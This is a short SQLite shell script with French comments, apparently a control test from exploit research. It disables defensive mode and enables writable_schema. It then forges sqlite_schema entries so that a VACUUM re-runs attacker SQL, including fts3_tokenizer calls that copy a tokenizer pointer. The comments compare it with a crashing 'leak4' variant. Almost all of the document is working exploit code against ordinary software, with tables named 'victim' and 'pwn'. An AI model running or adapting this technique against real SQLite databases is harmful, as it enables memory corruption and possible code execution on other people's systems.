-- Controle : rowid 20 enregistre 'copy' = pointeur de 'simple' (valide) et
-- rowid 21 interroge ft4 -> VACUUM rc=0, pwn2 contient c=1 (le declencheur
-- fonctionne sans casser le tokenizer simple). A comparer avec leak4 (crash).
.dbconfig defensive off
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
CREATE VIRTUAL TABLE ft4 USING fts4(body); INSERT INTO ft4 VALUES('hello world');
CREATE VIEW pwn1 AS SELECT 1 AS z;
CREATE VIEW pwn2 AS SELECT 1 AS z;
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(20,'table','pwn1','pwn1',2,'CREATE TABLE IF NOT EXISTS pwn1 AS SELECT fts3_tokenizer(''copy'', fts3_tokenizer(''simple'')) AS a');
INSERT INTO sqlite_schema(rowid,type,name,tbl_name,rootpage,sql) VALUES(21,'table','pwn2','pwn2',2,'CREATE TABLE IF NOT EXISTS pwn2 AS SELECT count(*) AS c FROM ft4 WHERE ft4 MATCH ''hello''');
